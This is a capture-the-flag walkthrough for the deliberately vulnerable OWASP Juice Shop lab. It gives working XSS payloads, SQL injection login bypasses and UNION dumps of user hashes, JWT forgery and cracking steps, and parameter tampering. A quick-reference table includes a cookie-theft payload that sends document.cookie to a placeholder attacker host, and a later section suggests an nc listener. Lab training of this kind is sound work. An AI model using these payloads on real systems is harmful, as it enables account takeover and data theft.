# OWASP Juice Shop — CTF Walkthrough

## Focus: XSS, Injection & Authentication

> Full solutions with payloads. Run Juice Shop at `http://localhost:3000` Open the score board first: `http://localhost:3000/#/score-board`

---

## 0. Setup — Find the Score Board (★☆☆☆☆)

The score board is itself a hidden challenge.

Navigate to: `http://localhost:3000/#/score-board`

This tracks all your solved challenges. Keep it open in a tab.

---

## 1. XSS Challenges

### 1.1 DOM XSS (★☆☆☆☆)

**Where:** Search bar (top of page)

**Payload:**

```
<iframe src="javascript:alert(`xss`)">
```

Type it into the search box and hit enter. An alert should fire. This is a basic reflected DOM XSS — the search term is inserted into the DOM without sanitisation.

**CTF lesson:** Always probe search fields, URL parameters, and anything reflected back on screen with `<script>`, `<img onerror=>`, and `<iframe>` variants.

---

### 1.2 Reflected XSS (★★★☆☆)

**Where:** Order tracking page

**Steps:**

1. Go to `http://localhost:3000/#/track-result`
2. The `id` query parameter is reflected unsanitised into the page
3. Craft this URL:

```
http://localhost:3000/#/track-result?id=<iframe src="javascript:alert(`xss`)">
```

**CTF lesson:** URL parameters fed into Angular/React front-ends are a common reflected XSS vector — don't just probe forms, probe URL params too.

---

### 1.3 Stored XSS — Product Reviews (★★★☆☆)

**Where:** Product review section

**Steps:**

1. Browse to any product (e.g. Apple Juice)
2. Submit a review containing:

```html
<iframe src="javascript:alert(`xss`)">
```

3. The payload is stored and fires whenever anyone views that product page.

**CTF lesson:** This is the same class of vulnerability as your admin-bot cookie challenge. If a stored payload fires in an admin's browser, you can steal their session cookie. In Juice Shop there's no bot, but the mechanic is identical.

---

### 1.4 Bonus: Client-Side XSS Filter Bypass (★★★★☆)

**Where:** User registration page (username field)

Juice Shop has a client-side filter that blocks `<script>` tags. Bypass it:

**Payload:**

```html
<<script>Foo</script>script>alert(`xss`)<</script>/script>
```

Or simply intercept the request in Burp and send the payload directly — client-side filters are never real security.

**CTF lesson:** Always bypass client-side validation by intercepting with Burp. The server is what matters.

---

## 2. SQL Injection Challenges

### 2.1 Login as Admin via SQLi (★★☆☆☆)

**Where:** Login page

**Payload (email field):**

```
' OR 1=1--
```

**Password:** anything

This logs you in as the first user in the database, which happens to be the admin.

**What's happening:**

```sql
-- Original query
SELECT * FROM Users WHERE email = '[input]' AND password = '[hash]'

-- After injection
SELECT * FROM Users WHERE email = '' OR 1=1--' AND password = '...'
-- The -- comments out the password check entirely
```

---

### 2.2 Login as Any User (★★☆☆☆)

**Where:** Login page

If you know a target email (e.g. from the customer list you can find via another challenge):

```
bender@juice-sh.op'--
```

Password: anything. The `--` comments out the password check.

---

### 2.3 SQLi — Search Products (★★★★☆)

**Where:** Search bar

Juice Shop uses a SQLite backend. Test with:

```
'))--
```

If the page breaks or returns unexpected results, the field is injectable. Try extracting data:

```
qwert')) UNION SELECT id, email, password, '4', '5', '6', '7', '8', '9' FROM Users--
```

This performs a UNION-based injection to dump the Users table into the product search results. You'll see hashed passwords appear as product descriptions.

**CTF lesson:** UNION injection requires matching the number of columns in the original query. Fuzz column count with `ORDER BY 1`, `ORDER BY 2` etc. until it breaks, then you know the column count.

---

### 2.4 Exfiltrate the Entire DB Schema (★★★★☆)

SQLite stores table definitions in `sqlite_master`:

```
qwert')) UNION SELECT sql, '2', '3', '4', '5', '6', '7', '8', '9' FROM sqlite_master--
```

This dumps CREATE TABLE statements for every table — gives you a full map of the database schema.

---

## 3. Authentication & Broken Access Control

### 3.1 Admin Section Access (★★☆☆☆)

**Where:** URL

Navigate directly to: `http://localhost:3000/#/administration`

You need to be logged in as admin (use the SQLi from 2.1 first). This page shows all users and reviews — no additional bypass needed once you're admin, Juice Shop just relies on the UI hiding the link.

**CTF lesson:** Always enumerate paths directly. Hidden UI ≠ access control.

---

### 3.2 Reset Admin Password via Security Question (★★★☆☆)

**Where:** Forgot Password page

**Steps:**

1. Go to `http://localhost:3000/#/forgot-password`
2. Enter: `admin@juice-sh.op`
3. Security question: "Your eldest siblings middle name?"
4. Answer: `Jim` (the answer is findable in a review the admin left)
5. Set a new password

**CTF lesson:** OSINT on the target app. Security question answers are often leaked elsewhere in the same application — reviews, comments, profile data.

---

### 3.3 JWT Token Manipulation (★★★★☆)

Juice Shop uses JWTs for session management. After logging in, grab your token from:

- Browser DevTools → Application → Local Storage → `token`

Decode it at [jwt.io](https://jwt.io/) or:

```bash
echo "YOUR.JWT.TOKEN" | cut -d'.' -f2 | base64 -d 2>/dev/null | python3 -m json.tool
```

**Attack — Algorithm None:** Some older Juice Shop versions are vulnerable to the `alg: none` attack:

1. Decode the header: `{"alg":"HS256","typ":"JWT"}`
2. Change to: `{"alg":"none","typ":"JWT"}`
3. Modify payload to set `"role":"admin"` or change `"email"` to admin's email
4. Re-encode header and payload (base64url, no padding)
5. Submit with empty signature: `header.payload.`

```bash
# Encode modified parts
echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr '+/' '-_' | tr -d '='
echo -n '{"email":"admin@juice-sh.op","role":"admin"}' | base64 | tr '+/' '-_' | tr -d '='
```

**CTF lesson:** Always check JWT `alg` header. `none`, `HS256→RS256 confusion`, and weak secrets are the three main JWT attack surfaces.

---

### 3.4 Weak JWT Secret (★★★★☆)

If `alg: none` is patched, try cracking the HMAC secret:

```bash
# Install jwt-cracker or use hashcat
hashcat -a 0 -m 16500 YOUR.JWT.TOKEN /usr/share/wordlists/rockyou.txt
```

Juice Shop's default secret is `insuperable` — weak enough to crack with rockyou.

Once you have the secret, forge any token you want using:

```bash
# Python
import jwt
payload = {"email": "admin@juice-sh.op", "role": "admin"}
token = jwt.encode(payload, "insuperable", algorithm="HS256")
```

---

### 3.5 Password Change without Old Password (★★★★☆)

**Where:** Change password page (`http://localhost:3000/#/privacy-security/change-password`)

**Steps:**

1. Log in as any user
2. Intercept the password change request in Burp
3. The request sends `current` (old password), `new`, and `repeat`
4. Delete the `current` parameter entirely from the request

Juice Shop fails to enforce the old password server-side if the parameter is missing.

**CTF lesson:** Parameter tampering — always try removing "security" parameters entirely rather than just changing their value.

---

## 4. Command Injection

Juice Shop doesn't have many traditional OS command injection challenges, but there are relevant injection points:

### 4.1 Server-Side XSS / Template Injection via PDF (★★★★★)

**Where:** Request Data Export (`http://localhost:3000/#/privacy-security/data-export`)

**Steps:**

1. Log in as any user
2. Request a data export
3. The PDF is generated server-side using your profile data
4. Modify your username to contain an SSTI payload before requesting the export:

```
{{7*7}}
```

If the output PDF shows `49`, template injection is confirmed.

**CTF lesson:** Any feature that generates a document (PDF, report, invoice) from user data is worth probing for SSTI — the template engine processes your input server-side.

---

## 5. Quick Reference — Reusable Payloads

|Attack|Payload|
|---|---|
|Basic XSS|`<script>alert(1)</script>`|
|XSS (iframe)|`<iframe src="javascript:alert(1)">`|
|XSS (img)|`<img src=x onerror=alert(1)>`|
|Cookie theft|`<script>fetch('http://YOUR_IP:PORT/?c='+document.cookie)</script>`|
|SQLi login bypass|`' OR 1=1--`|
|SQLi comment target|`target@email.com'--`|
|SQLi UNION test|`' UNION SELECT NULL--`|
|JWT none alg|Change `alg` to `none`, strip signature|
|Remove param|Delete `current=` from password change request|

---

## 6. Suggested Attack Order

1. ★☆☆☆☆ Find the score board
2. ★☆☆☆☆ DOM XSS via search
3. ★★☆☆☆ SQLi login as admin
4. ★★☆☆☆ Access `/administration`
5. ★★★☆☆ Reflected XSS via URL param
6. ★★★☆☆ Stored XSS via product review
7. ★★★☆☆ Admin password reset via security question
8. ★★★★☆ UNION SQLi to dump users
9. ★★★★☆ JWT manipulation
10. ★★★★☆ Password change without current password

---

## 7. Tools to Use Alongside Juice Shop

- **Burp Suite** (already on Kali) — intercept and modify every request
- **jwt.io** — decode/inspect tokens
- **SQLmap** — `sqlmap -u "http://localhost:3000/rest/products/search?q=test" --dbs` (fun to try even though manual is better practice)
- **webhook.site** — for XSS cookie exfil testing
- `nc -lvnp 4444` — for any callback that doesn't need HTTP

---

_Juice Shop version used: latest (`bkimminich/juice-shop`). Some challenge behaviour may vary slightly between versions._